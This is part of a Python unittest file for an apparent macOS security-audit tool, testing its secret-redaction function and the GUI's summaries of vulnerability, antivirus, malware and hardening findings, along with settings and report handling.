                     'the key=value pairs', 'grep -E a:b f', '--pinentry-mode loopback', '/Users/Shared/x',
                     'the secret_key parameter and update_key function', '/usr/local/bin/tokend: started',
                     'Tokenizer::parseError and password reset token: validation', 'tar -b 20 -cf x',
                     'the Set-Cookie: header. Missing authorization: attackers win', 'code --password-store basic',
                     'process --auth none', 'tool --password ~/pw.txt', 'The -H X-Hub-key: header allows spoofing'):
            self.assertEqual(ai.redact(text), text)
        home = os.path.expanduser('~')
        self.assertEqual(ai.redact(home.upper().replace('/USERS', '/Users') + '/a'), '~/a')
        text = ai.redact('Found in %s on %s.' % (os.path.join(home, 'Downloads', 'a.dmg'), platform.node()))
        self.assertNotIn(home, text)
        self.assertIn('~/Downloads/a.dmg', text)
        if len(platform.node()) > 2:
            self.assertNotIn(platform.node(), text)
        started = time.time()
        ai.redact('token' * 20000)
        ai.redact('authorization:' + ' ' * 40000 + '"')
        self.assertLess(time.time() - started, 1)


@unittest.skipIf(gui is None, 'tkinter not available')
class Window(unittest.TestCase):
    RESULT = {
        'vulnerabilities': {
            'findings': [{'severity': 'Critical', 'kev': True}, {'severity': 'High'}, {'severity': 'Low'}],
            'plan': [{'confidence': 'confirmed'}, {'confidence': 'name'}],
        },
        'virus': {'xprotect': {'available': True, 'launch_scans': True}, 'gatekeeper': True,
                  'detections': [{}, {}],
                  'findings': [{'severity': 'High', 'title': 'Unresolved detection by XProtect Remediator: X',
                                'detail': '/tmp/bad', 'fix': 'Restart.'}]},
        'malware': {'findings': [{'severity': 'Info', 'title': 'noise'},
                                 {'severity': 'Medium', 'category': 'Process', 'title': 'odd', 'fix': 'Look.'}]},
        'hardening': [
            {'status': 'pass', 'severity': 'High', 'title': 'ok', 'current': 'On'},
            {'id': 'filevault', 'status': 'fail', 'severity': 'Critical', 'title': 'FileVault is on',
             'current': 'FileVault is Off.', 'why': 'Encrypts the disk.', 'steps': ['Turn it on.'],
             'commands': ['sudo fdesetup enable']},
            {'id': 'guest', 'status': 'warn', 'severity': 'High', 'title': 'Guest account is off', 'current': 'On',
             'caution': 'Guests lose access.'},
        ],
    }

    def test_summary_figures(self):
        s = gui.card_figures(self.RESULT)
        self.assertEqual(s['vuln'], {'total': 3, 'critical': 1, 'high': 1, 'kev': 1, 'products': 1})
        self.assertEqual(s['virus'], {'on': True, 'launch_scans': True, 'unresolved': 1, 'detections': 2})
        self.assertEqual(s['malware'], {'leads': 1, 'serious': 0})
        self.assertEqual(s['hardening'], {'fail': 1, 'warn': 1, 'pass': 1})
        off = dict(self.RESULT, virus=dict(self.RESULT['virus'], gatekeeper=False))
        self.assertFalse(gui.card_figures(off)['virus']['on'])

    def test_parts_not_run_are_left_out(self):
        self.assertEqual(gui.card_figures({'vulnerabilities': None, 'virus': None}), {})

    def test_every_plan_group_has_a_short_title(self):
        self.assertEqual(set(t for _, t in fix_matrix.PLAN_GROUPS), set(gui.SHORT_GROUPS))

    def test_took_text(self):
        self.assertEqual(gui.took_text(44.6), '45 s')
        self.assertEqual(gui.took_text(192), '3 min 12 s')

    def test_damaged_window_settings(self):
        stub = mock.Mock(parts={})
        gui.App._restore_choices(stub, {'parts': ['cve'], 'scan': 'nope'})
        stub._scan_changed.assert_called_once_with()

    def test_choices_round_trip(self):
        folder = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, folder)
        self.assertEqual(gui.load_choices(folder), {})
        gui.save_choices(folder, {'parts': {'virus': False}, 'scan': 'quick', 'update_db': False})
        self.assertEqual(gui.load_choices(folder)['scan'], 'quick')
        with open(os.path.join(folder, gui.WINDOW_SETTINGS), 'w') as f:
            f.write('[1, 2]')
        self.assertEqual(gui.load_choices(folder), {})

    def test_findings_rows(self):
        rows = gui.findings_rows(self.RESULT)
        # A Suggested row ranks with the Low findings whatever its own severity.
        self.assertEqual([r[0] for r in rows], ['Critical', 'High', 'Medium', 'High'])
        self.assertEqual(rows[3][1], 'Suggested')  # shown with its own severity, as in the report
        fv = rows[0]
        self.assertEqual(fv[2], 'Now: FileVault is Off. Goal: FileVault is on')  # one full stop
        self.assertIn('Terminal: sudo fdesetup enable', fv[4])
        self.assertEqual(rows[1][3], '/tmp/bad')
        self.assertEqual(rows[3][2], 'Now: On. Goal: Guest account is off')
        self.assertIn('Note: Guests lose access', rows[3][4])
        self.assertTrue(fv[5]['admin'] and fv[5]['run'])
        self.assertEqual(rows[1][5]['open'], actions.PRIVACY_SECURITY)

    def test_database_status_with_a_hash_in_the_path(self):
        d = os.path.join(tempfile.mkdtemp(), 'a#b')
        os.makedirs(d)
        self.addCleanup(shutil.rmtree, os.path.dirname(d))
        db = sqlite3.connect(os.path.join(d, 'cvedb.sqlite'))
        db.executescript("CREATE TABLE cves(id); INSERT INTO cves VALUES ('CVE-1');"
                         "CREATE TABLE sources(checked_at); INSERT INTO sources VALUES (1796680000);")
        db.commit()
        db.close()
        with mock.patch.object(gui, 'DATA', d):
            self.assertEqual(gui.database_status()[0], 1)
        self.assertEqual(os.listdir(os.path.dirname(d)), ['a#b'])  # no stray file named "a"

    def test_window_skips_report_without_meta(self):
        with tempfile.TemporaryDirectory() as folder:
            for name, data in (('report-20261208-090001.json', 'null'), ('report-20261208-090000.json', '{"meta": {}}')):
                with open(os.path.join(folder, name), 'w') as f:
                    f.write(data)
            with mock.patch.object(gui, 'REPORTS', folder):
                self.assertEqual(gui.latest_report(), (os.path.join(folder, 'report-20261208-090000.json'), {'meta': {}}))


if __name__ == '__main__':
    unittest.main()
